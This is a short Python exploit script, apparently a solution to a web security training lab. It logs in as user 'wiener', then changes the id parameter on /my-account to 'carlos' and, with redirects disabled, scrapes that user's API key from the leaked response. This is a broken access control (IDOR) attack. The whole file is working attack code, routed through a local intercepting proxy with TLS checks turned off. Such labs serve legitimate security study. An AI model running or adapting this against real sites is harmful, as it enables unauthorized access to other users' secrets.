import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def get_csrf_token(s,url):
	r=s.get(url+'/my-account',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find('input',{'name':'csrf'})['value']
	return csrf

def access_control(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		res=s.get(url+'/my-account?id=carlos',verify=False,proxies=proxies,allow_redirects=False)
		soup=BeautifulSoup(res.text,'html.parser')
		key=soup.find(string=re.compile(r"Your API Key is: .*"))
		print(key)
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)

